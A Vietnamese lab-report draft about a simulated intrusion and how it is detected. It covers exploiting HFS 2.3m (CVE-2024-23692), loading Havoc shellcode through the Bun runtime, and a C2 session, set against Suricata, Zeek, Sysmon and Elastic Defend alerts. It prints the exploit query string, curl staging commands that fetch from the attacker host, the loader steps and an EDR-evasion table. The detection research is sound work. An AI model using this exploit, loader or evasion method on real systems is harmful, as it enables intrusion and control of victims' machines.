# Bản nháp mục 4.7 cho báo cáo (Word): Kịch bản 7 — Khai thác web HFS → BYOSI (Bun) → C2 Havoc

> **Lưu ý (02/01/2027):** báo cáo nhóm hiện có 4.7 = "Phát hiện SYN flood" và 4.8 = "Điều tra lỗi 502 và quản lý case".
> Phần HTTPS của kịch bản này được viết lại thành **mục 4.9** — xem [doc-4.9-https-visibility.md](doc-4.9-https-visibility.md).
> File này giữ làm bản chi tiết (truy vấn/evidence); **không dùng số 4.7** khi chèn vào báo cáo.

Bổ sung chương 4. Khung heading: 4.7.1 Mục tiêu, 4.7.2 Ngữ cảnh và Mô hình triển khai, 4.7.3 Quy trình triển khai, 4.7.4 Kết quả và đánh giá. Đánh số 4.7 (4.4 Kịch bản 2, 4.5 Kịch bản 3, 4.6 Kịch bản 4).

Ảnh dùng: `evidence/s7-02-havoc-sessions.png`, `evidence/s7-01-havoc-listener.png`. Số liệu & truy vấn đầy đủ ở `evidence/s7-findings.md`.

---

## 4.7. Kịch bản 7: Khai thác web HFS 2.3m → BYOSI (Bun) → C2 Havoc

### 4.7.1. Mục tiêu

Kịch bản trả lời hai câu hỏi cùng lúc: (1) cảm biến mạng dựng lại được đến đâu một chuỗi xâm nhập mô phỏng trong lab, khi kẻ tấn công khai thác web, nạp payload bằng runtime hợp pháp (BYOSI) và mở kênh C2 mã hoá; (2) khi đó lớp host (Sysmon, Elastic Defend) nói thêm được gì, và vì sao hai lớp phải đứng cạnh nhau.

- Nạn nhân: Windows 10 **DESKTOP-A0IFTCS** chạy web server **HFS 2.3m** (lỗi SSTI **CVE-2024-23692**).
- Kẻ tấn công: **Ubuntu 24.04 WSL2** trên cùng máy host (không dùng Kali): khai thác web, dựng staging và C2 **Havoc**.
- Sau chỗ đứng: dùng **Bun** — runtime JavaScript có chữ ký số, thuộc nhóm "Bring Your Own Interpreter" (BYOSI) — chạy script JS; script gọi FFI (`bun:ffi`) để nạp Havoc Demon shellcode vào bộ nhớ rồi gọi shellcode qua callback.
- Người phòng thủ: SOC Alerts → Hunt → PCAP → Detections.

Kỹ thuật ATT&CK: **T1190 — Exploit Public-Facing Application**; **T1059.007 — Command and Scripting Interpreter: JavaScript** (Bun); **T1105 — Ingress Tool Transfer**; **T1071.001 — Application Layer Protocol: Web Protocols**; **T1573 — Encrypted Channel**. Kịch bản dừng ở bước có session C2; discovery và exfil chưa chạy nên không tính T1087/T1041.

### 4.7.2. Ngữ cảnh và Mô hình triển khai

#### 4.7.2.1. Ngữ cảnh

Lab dùng hai dải: **VMnet2** `192.168.100.0/24` — nơi cổng bắt gói `ens224` của cảm biến nhìn thấy mọi gói tin; và **VMnet8** `192.168.182.0/24` — nạn nhân dùng NIC này để tới Fleet/Elasticsearch và tới `192.168.182.10` (không đi qua cảm biến).

Kẻ tấn công không phải một VM riêng mà là **WSL2 trên chính máy host**; WSL nằm sau NAT nên khi nạn nhân đi vào VMnet2 thì source là **192.168.100.1** (adapter VMnet2 của host).

Ở bản chạy ghi số liệu 27/12, nạn nhân gọi staging/C2 qua **portproxy** của host (443 và 8080 → `172.22.72.179`) kèm firewall mở TCP 443, 8080 từ `192.168.100.0/24`. Ở bản 02/01/2027, hạ tầng tấn công được public qua **Cloudflare Quick Tunnel** — staging `cloudflared tunnel --url http://localhost:8080` và C2 `cloudflared tunnel --url https://172.22.72.179:443`; nạn nhân tải file từ `https://<staging>.trycloudflare.com` và Demon kết nối `Hosts` = hostname tunnel C2 (PortBind/PortConn 443). Khi đó không cần portproxy, nhưng traffic nạn nhân → Cloudflare đi theo default route **VMnet8 (NAT)** nên **không qua `ens224`** — cảm biến không thấy phần tải file + C2 qua tunnel.

#### 4.7.2.2. Mô hình triển khai

| Máy | Dải | IP | Vai trò |
|---|---|---|---|
| Security Onion (sensor + SOC) | VMnet2 (ens224) / VMnet8 | — / 192.168.182.10 | Cảm biến (Suricata, Zeek, PCAP) |
| Windows 10 (DESKTOP-A0IFTCS) | VMnet2 / VMnet8 | 192.168.100.130 / 192.168.182.130 | Nạn nhân: HFS :80, Elastic Agent + Defend + Sysmon |
| Máy host — adapter VMnet2 | VMnet2 | 192.168.100.1 | Cửa vào đường dữ liệu + portproxy 443/8080 |
| Ubuntu 24.04 WSL2 (attacker) | NAT của host | 172.22.72.179 | thử nghiệm, Havoc (443), staging (8080) |

#### 4.7.2.3. Mô tả các thành phần

1. **HFS 2.3m** trên Windows — web server nạn nhân (cổng 80).
2. **Elastic Agent + Elastic Defend + Sysmon** trên Windows — host telemetry; agent gửi về Elasticsearch qua VMnet8.
3. **Security Onion** — Suricata/Zeek/PCAP đặt trên VMnet2; SOC console để Alerts/Hunt/PCAP.
4. **WSL2** — Havoc teamserver (40056), listener HTTPS 443, staging HTTP 8080.
5. **PoC CVE-2024-23692** — script Python gửi 1 request GET tới HFS để chạy lệnh.

### 4.7.3. Quy trình triển khai

#### 4.7.3.1. Chuẩn bị nạn nhân

Cài HFS 2.3m, chạy cổng 80 dưới user `windows`, bật "Server" và mở firewall. Elastic Defend được đổi `windows.malware.mode` của policy từ *prevent* sang *detect* để HFS chạy được (chế độ prevent từng chặn `hfs.exe` ở lần thử trước); các lớp *behavior* và *memory* vẫn bật. Sysmon và Elastic Agent chạy xuyên suốt.

#### 4.7.3.2. Hạ tầng tấn công

Trên WSL: Havoc teamserver; listener loại HTTPS, **PortBind = PortConn = 443**. Ở bản 27/12 Hosts = `192.168.100.1` (qua portproxy); ở bản 02/01/2027 Hosts = hostname tunnel C2 (`https://<c2>.trycloudflare.com`) và staging đi qua tunnel `http://localhost:8080`. Sinh **Demon shellcode (x64)** từ listener (bản dùng cho số liệu 27/12: SHA256 `cc34518e…`), XOR bằng `scripts/xor_pack.py` (key `S7K3y-2026`) → `demon.x64.bin.xor`. Staging phục vụ: `bun.exe` (162.563.160 B, v1.5.0, Authenticode Codeblog CORP), `bun_loader.js`, `run_bun.bat`, `stage.bat`, `demon.x64.bin.xor`. Trong `stage.bat` chỉ có **một biến** `BASE` (URL tunnel staging) cần sửa mỗi lần tạo tunnel; `bun_loader.js` nhận URL shellcode qua `process.argv[2]`; `stage.bat` tự detach (`--bg`), có chống chạy chồng + tự xoá lock quá 120s.

*Hình 4.7-1: Cấu hình listener Havoc — Hosts = 192.168.100.1, PortBind/PortConn = 443 (evidence/s7-01-havoc-listener.png).*

#### 4.7.3.3. Khai thác HFS (CVE-2024-23692)

HFS 2.3m ghép tham số `search` vào nội dung trước khi template engine xử lý. PoC (mặc định) gửi một GET:

    /?n=%0A&cmd=<lệnh URL-enc>&search=%25xxx%25url%25:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}

- `%25` → `%` kích hoạt symbol `%url%` echo phần URL vào template;
- `:%password%}` thoát escape để chèn macro `{.exec|{.?cmd.}|timeout=15|out=abc.}` — lấy chuỗi lệnh từ tham số `cmd` và chạy (nhánh captureExec; cả hai nhánh đều `out=abc`; `--show` dùng thêm khối `{.?n.}{.?n.}RESULT:{.?n.}{.^abc.}===={.?n.}` để in output nhưng thiếu `{.break.}` nên chạy lặp);
- `{.break.}` để HFS dừng xử lý template sau lần đầu — **thiếu nó, mỗi request chạy lệnh nhiều lần**: đo được 7 lần tải `stage.bat` trong một request (12:29:57 và 12:34:34); cửa sổ 15 phút 11:16–11:31Z có 14 `cmd.exe` + 7 `deno.exe` (đo lúc 11:31Z; evidence §8). Sau khi thêm `{.break.}`: 1 request = 1 tiến trình.

Lệnh chạy dưới user của `hfs.exe` (`windows`) và **không dùng PowerShell** — dùng thẳng `cmd /c`; chỉ thử một lần `powershell -enc` và đã bỏ vì OPSEC kém.

Hai bước:

    cmd /c curl.exe -s -o C:\Users\windows\stage.bat http://192.168.100.1:8080/stage.bat
    cmd /c C:\Users\windows\stage.bat

`stage.bat` tải `bun.exe`, `bun_loader.js`, `run_bun.bat` rồi `start` Bun (tách tiến trình để không bị timeout của macro HFS cắt).

#### 4.7.3.4. BYOSI: Bun nạp Demon shellcode

Bun được đặt tại `C:\Program Files\Bun\bun.exe` (lý do ở 4.7.4). Script `bun_loader.js` dùng `bun:ffi`:

1. `fetch` `demon.x64.bin` từ `http://192.168.100.1:8080`;
2. `VirtualAllocExNuma` cấp vùng nhớ **RWX**, `memcpy` shellcode vào;
3. gọi shellcode qua callback `EnumUILanguagesW` (giữ tiến trình sống bằng `setInterval`).

Bun chạy: `"C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js"`. Sysmon ghi 3 lần tiến trình `bun.exe` (12:34:53 từ `C:\Users\windows`, 12:39:39 và 12:51:46 từ `C:\Program Files\Bun\`).

*Hình 4.7-2: Havoc client — 3 session `bun.exe` (evidence/s7-02-havoc-sessions.png).*

Trước Bun, đường Deno đã chạy **7 lần** lúc 11:28:44–11:28:56Z (command line `deno.exe run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`); rule `Suspicious JavaScript Execution via Deno` bắn **7 alert** (event.type allowed) → chuyển sang Bun.

#### 4.7.3.5. Điều tra trên SOC

Từ dashboard, dùng Hunt với các truy vấn:

    rule.name: "ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)"
    event.dataset: zeek.http and source.ip: 192.168.100.1 and destination.ip: 192.168.100.130
    event.dataset: zeek.conn and source.ip: 192.168.100.130 and destination.ip: 192.168.100.1 and destination.port: 443
    rule.name: "ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed"
    event.dataset: zeek.file and client.ip: 192.168.100.130
    event.module: endpoint and event.kind: alert

Alert Suricata có `suricata.capture_file` để mở PCAP; `zeek.http` giữ nguyên URI (gồm cả lệnh trong `cmd=`); `zeek.file` cho kích thước + md5 tệp đã tải; `zeek.ssl` ghi lần bắt tay TLS tới C2. Lưu ý: `zeek.file` không có trường tên tệp (`file.name` = null) — tên tệp suy từ URI của `zeek.http`; `bun.exe` không có md5 trong `zeek.file` (bị bỏ qua do kích thước) — đối chiếu sha256 từ file staging.

#### 4.7.3.6. Phía host

Sysmon ghi command line của `cmd.exe` (parent `hfs.exe`, user `windows`), `curl.exe` và `bun.exe`. Elastic Defend sinh 7 alert trong cửa sổ đo.

### 4.7.4. Kết quả và đánh giá

Số đo ngày **2026-12-27, cửa sổ 12:20–12:55 UTC** (19:20–19:55 +07) trên sensor `192.168.182.10`.

Tổng trong cửa sổ: **193** alert Suricata, **74** `zeek.http`, **74** `zeek.file`, **138** sự kiện Sysmon Process Create, **7** alert Elastic Defend, **54** kết nối .130→.100.1 (52×8080, 2×443). Mã bằng chứng N1–N6/H1–H3 định nghĩa ở `evidence/s7-findings.md` §0.

| Tính năng cần chứng minh | Công nghệ | Lớp | Kết quả trong lab | Bằng chứng |
|---|---|---|---|---|
| Phát hiện khai thác web | Suricata — ET WEB_SPECIFIC_APPS Rejetto HFS Template Injection (CVE-2024-23692) | network | 22 alert / 35 phút | N1 |
| Dựng lại phiên web | Zeek — `zeek.http` | network | 22 request exploit `GET /?…&cmd=…&search=…` — 200 OK | N2 |
| Nhận diện tệp đã tải | Zeek — `zeek.file` (size, md5; sha256 đối chiếu local) | network | stage.bat 293 B; bun.exe 162.563.160 B (không md5); bun_loader.js 1.458 B; run_bun.bat 136 B (bản cũ 132 B); demon.x64.bin 101.375 B | N3 |
| Phát hiện tải công cụ / shellcode | Suricata — ET INFO Python SimpleHTTP ServerBanner (52), ET HUNTING curl UA to Dotted Quad (49), ET HUNTING Rejetto HTTP File Server Response (22), 4 rule PE/.bin ×9 (36), ET HUNTING Generic .bin download (3), rule khác (6) | network | các rule bắn đúng lúc tải; tổng 193 | N4 |
| Phát hiện kênh C2 TLS | Suricata — ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed | network | **3** alert (12:34:59, 12:39:43, 12:51:48) | N5 |
| Kết nối C2 | Zeek — `zeek.conn` + `zeek.ssl` | network | 54 kết nối .130→.100.1 (52×8080, 2×443 đã đóng), 3 SSL | N6 |
| Tiến trình + command line trên host | Sysmon (event.code 1) | host | 138 process create (86 cmd, 49 curl, 3 bun) | H1 |
| EDR đánh giá hành vi | Elastic Defend | host | 7 alert / 5 rule (bảng dưới) | H2 |
| Session C2 | Havoc client | hạ tầng | 3 session `bun.exe` | H3 |

#### 4.7.4.1. Host visibility: network thấy gì, agent thấy gì

| Câu hỏi điều tra | Network (Zeek · Suricata · PCAP) | Agent (Sysmon · Defend) |
|---|---|---|
| Có hoạt động không? | Có — 22 request exploit, kết nối tải file (8080), 2 kết nối C2 (443) đã đóng (kết nối thứ 3 còn mở, chưa có bản ghi) | Có — 138 process create; 7 alert |
| Lệnh gì được chạy? | **thấy** — lệnh nằm ngay trong query string `cmd=` của URI | command line đầy đủ (cmd / curl / bun) |
| Tiến trình nào? | không thấy tên tiến trình; suy từ lệnh | `hfs.exe → cmd.exe → curl.exe / bun.exe` |
| Tải gì về? | `zeek.file` size + md5 (bun.exe 162.563.160 B, demon.x64.bin 101.375 B) | file + hash (Sysmon) |
| Có mã độc trong bộ nhớ? | không thấy | **có** — bắt đầu từ lúc `bun.exe` chạy |
| Kênh C2? | **thấy** — TLS tới 192.168.100.1:443, chứng chỉ Havoc bị Suricata nhận diện | chỉ thấy `bun.exe` chạy + alert bộ nhớ; không có network telemetry của Defend trong cửa sổ đo (chưa kiểm chứng) |
| Ai chạy? user nào? | không có trường người dùng | `windows` (Sysmon), `windows@DESKTOP-A0IFTCS` (Havoc) |

Alert host trong cửa sổ đo (7):

| Giờ (UTC) | Rule | Loại | executable |
|---|---|---|---|
| 12:33:58 | Suspicious PowerShell Execution | behavior | powershell.exe (thử `--ps`) |
| 12:34:58 | Shellcode API behavior from a signed module | behavior | C:\Users\windows\bun.exe |
| 12:35:01 | Windows.Trojan.Generic | memory_signature | C:\Users\windows\bun.exe |
| 12:39:45 | Windows.Trojan.Generic | memory_signature | C:\Program Files\Bun\bun.exe |
| 12:51:47 | Execution from Suspicious Stack Trailing Bytes | behavior | C:\Program Files\Bun\bun.exe |
| 12:51:47 | Library Loaded via a CallBack Function | behavior | C:\Program Files\Bun\bun.exe |
| 12:51:49 | Windows.Trojan.Generic | memory_signature | C:\Program Files\Bun\bun.exe |

#### 4.7.4.2. Kết luận: BYOSI che được gì, không che được gì

- **Đổi runtime:** Deno chạy 7 lần lúc 11:28:44–11:28:56Z → rule `Suspicious JavaScript Execution via Deno` bắn 7 alert (event.type allowed); chuyển sang Bun — không có rule Windows tương đương và vẫn là binary ký số.
- **Vị trí:** `Shellcode API behavior from a signed module` bắn khi `bun.exe` nằm ở `C:\Users\windows`; rule loại trừ `protection_provenance_path` dưới `c:\program files\*`, nên chuyển sang `C:\Program Files\Bun\` thì alert này **hết** (12:39:45 chỉ còn memory signature). Lưu ý: token của HFS **không** ghi được Program Files — cần quyền admin/pre-install; đây là giả định phải nói rõ.
- **Không che được:** `Windows.Trojan.Generic` là **signature quét bộ nhớ** trên shellcode Demon (event.type `["info","start","allowed"]` — detect, không chặn; C2 vẫn Established). Lần chạy 12:51 còn phát sinh thêm `Library Loaded via a CallBack Function` và `Execution from Suspicious Stack Trailing Bytes`. Vì vậy không thể nói BYOSI "qua mặt EDR": nó chỉ tránh được nhóm rule dựa trên *tiến trình/chữ ký module*, còn hành vi và bộ nhớ thì EDR vẫn thấy.
- **Lớp mạng đứng độc lập:** cả hai phát hiện quan trọng nhất của kịch bản — **khai thác** (rule ET CVE-2024-23692, 22 alert) và **kênh C2** (chứng chỉ Havoc, 3 alert) — đều đến từ Suricata/Zeek, không cần agent; PCAP có sẵn qua `suricata.capture_file`. Ngược lại, câu *ai chạy, lệnh gì, tiến trình cha là gì* phải có Sysmon.

#### 4.7.4.3. Quá trình thử né các rule Elastic

| Rule (rule.id) | Điểm bắt | Đã làm | Kết quả |
|---|---|---|---|
| Suspicious PowerShell Execution (65784f6e…) | process.name powershell.exe + parent/command line | bỏ PowerShell, lệnh đi qua tham số URL `cmd` + `cmd /c` | 1 alert duy nhất lúc 12:33:58 (bản `--ps`); không tái diễn |
| Suspicious JavaScript Execution via Deno (ff18d24b…) | deno.exe + command line chứa `*http*`/`*eval(*`; action kill_process | đã chạy Deno lúc 11:28Z → chuyển Bun | **7 alert** (11:28:50–11:28:57Z, allowed); không có rule tương đương cho Bun |
| Shellcode API behavior from a signed module (947ad28a…) | VirtualAlloc/VirtualProtect + provenance trusted + **không** dưới `c:\program files\*` | chuyển bun.exe → `C:\Program Files\Bun\bun.exe` (cần admin) | alert hết ở lần 12:39 (chỉ còn memory signature) |
| Windows.Trojan.Generic (9997489c…) | memory_signature scan trên shellcode | chưa | vẫn báo; event.type `["info","start","allowed"]` — detect, không chặn |
| Library Loaded via a CallBack Function (fae9f554…) / Execution from Suspicious Stack Trailing Bytes (0a26ccb6…) | behavior callback / stack trailing bytes | chưa | bắn ở lần 12:51 |
| Shellcode Execution via a CallBack Function | callback EnumUILanguages* + module không tin cậy | dùng Bun ký số | không có alert |
| Ingress Tool Transfer via CURL | parent cmd line phải chứa "curl" | curl nằm trong stage.bat | không có alert |

Tóm lại: né được 3 thứ (bỏ PowerShell, đổi Deno→Bun, đặt binary dưới Program Files) và **không** né được memory
signature + hai rule callback/stack ở lần 12:51 — nên không thể nói BYOSI "qua mặt EDR". Điều kiện rule, rule.id và
diễn biến từng phút ghi ở `evidence/s7-elastic-evasion.md`.

#### 4.7.4.4. Giới hạn

- Attacker là WSL2 sau NAT nên source IP trên VMnet2 là `192.168.100.1` (host) — không phải IP "attacker"; ba session Havoc hiển thị External `172.22.64.1` (NAT của WSL).
- Discovery đã chạy ngày 02/01/2027 (screenshot, whoami, bofbelt, download 1 file — mục 4.7.4.5); exfil dữ liệu lớn chưa chạy.
- Lần chạy thử `--ps` (powershell -enc) tạo alert `Suspicious PowerShell Execution` — đã bỏ, mặc định dùng `cmd /c`.
- Số liệu mạng ở 4.7.4 là bản chạy portproxy 27/12. Bản 02/01/2027 dùng Cloudflare tunnel: HTTPS tải file + C2 đi qua VMnet8 nên cảm biến **không thấy**; vẫn thấy request khai thác HFS trên VMnet2 và DNS query tới trycloudflare.com (5 alert, evidence/s7-07-so-alerts.png). Muốn SO thấy cả HTTPS thì dùng portproxy hoặc cho victim ra Internet qua VMnet2.
- Trên host có lúc mất listener portproxy (iphlpsvc) → nạn nhân không tải được file (PoC "không ổn định"); đã thêm retry cho curl và guard cho `stage.bat`.
- Số alert Suricata/Zeek trong cửa sổ gồm cả các lần thử/sửa PoC (12:29–12:34); không phải một lần chạy sạch.

#### 4.7.4.5. Kiểm tra session C2 (02/01/2027)

Sau khi session về (Havoc client: Agent `34F90928` authenticated as `DESKTOP-A0IFTCS\windows`, Internal
`192.168.182.130`, Process `bun.exe` PID 7116, lúc 10:54:00), các lệnh kiểm tra session đã chạy — không spawn
shell:

| Thời điểm | Lệnh (Havoc) | Kết quả |
|---|---|---|
| 10:59:22 | `screenshot` | Thành công; `download C:\Users\windows\bun_loader.js` 1,82 kB |
| 11:13:20 | `whoami` (chạy dạng BOF, không tạo `cmd.exe`) | User `DESKTOP-A0IFTCS\windows`, SID …-1001; nhóm Administrators; **High Mandatory Level**; `SeImpersonatePrivilege` Enable |
| 11:14:14 | `bofbelt` | Windows 10 Education build 19045 x64; IP 192.168.100.130; `IsLocalAdmin: Yes`; Integrity High; AV/EDR thấy **Windows Defender + Elastic Security**; UAC bật; cửa sổ mở có HFS 2.3m |

Điểm đáng nói: BOF chạy trong tiến trình `bun.exe` nên **không có command line mới trong Sysmon** (không tạo tiến trình con) — đây là giới hạn của Sysmon nếu chỉ trông vào process-create; muốn thấy phải có EDR.

*Hình 4.7-3: PoC HFS — `--show` trả `desktop-a0iftcs\windows` (evidence/s7-03-poc.png).*
*Hình 4.7-4: Log staging — GET `stage.bat`, `bun_loader.js`, `run_bun.bat`, `demon.x64.bin.xor` từ 172.22.64.1 (evidence/s7-04-flow.png).*
*Hình 4.7-5: Havoc client — session `bun.exe` PID 7116 healthy, screenshot loot + màn hình nạn nhân (Elastic Defend) (evidence/s7-05-session-download.png).*
*Hình 4.7-6: Havoc console — session 34F90928, screenshot, download `bun_loader.js` 1,82 kB, `whoami` High Mandatory Level (evidence/s7-06-whoami.png).*
*Hình 4.7-7: SO Alerts 1 giờ — 89 alert / 6 nhóm: CVE-2024-23692 (24), Rejetto response (25), Python SimpleHTTP banner (17), curl UA to Dotted Quad (16), DNS query trycloudflare.com (5), PowerShell NoProfile (2) (evidence/s7-07-so-alerts.png).*

Alert trên **SO** của lần chạy 02/01/2027 (cửa sổ 1 giờ, 89 alert / 6 nhóm): nhóm mạnh nhất vẫn là
`ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)` **24** và
`ET HUNTING Rejetto HTTP File Server Response` **25**; ngoài ra `ET INFO Python SimpleHTTP ServerBanner` 17,
`ET HUNTING curl User-Agent to Dotted Quad` 16, `ET INFO Observed DNS Query to Commonly Abused Cloudflare Domain
(trycloudflare.com)` **5** và `ET ATTACK_RESPONSE PowerShell NoProfile Command Received In Powershell Stagers` 2.
Tức là với tunnel, cảm biến vẫn thấy **DNS query tới trycloudflare.com** (nạn nhân phân giải tên qua NIC VMnet2) và
request khai thác HFS; còn **HTTPS tới Cloudflare** (tải file, C2) đi VMnet8 nên không có alert tương ứng.

## Ghi chú cho người duyệt (không đưa vào báo cáo)

- Số liệu đo 2026-12-27 12:20–12:55Z từ ES trên sensor; chi tiết ở `evidence/s7-findings.md`.
- Cửa sổ có nhiều lần chạy/sửa PoC (7× tải stage.bat do thiếu `{.break.}`; 3 lần bun; 3 session Havoc). Nếu cần bảng gọn, lấy lần 12:39 (chỉ còn memory_signature).
- Deno chạy 7 lần lúc 11:28:44–11:28:56Z (ngoài cửa sổ 12:20–12:55Z) → 7 alert Deno; cả ngày 27/12 có 265 alert endpoint (gồm 95 Unbacked Shellcode from Unsigned Module, 36 Suspicious PowerShell Execution, …).
- Ảnh Havoc do nhóm chụp lúc 19:52 +07.
- Copy `bun.exe` vào `C:\Program Files\Bun` phải làm bằng quyền admin (vmrun elevated), không làm được qua HFS.
- HFS chạy dưới token **không elevated** của user `windows`.
- Tên file trong `zeek.file` không có (file.name null) — tên tệp suy từ URI của `zeek.http`; md5/size từ `zeek.file`; sha256 lấy từ file local trong staging (đối chiếu).
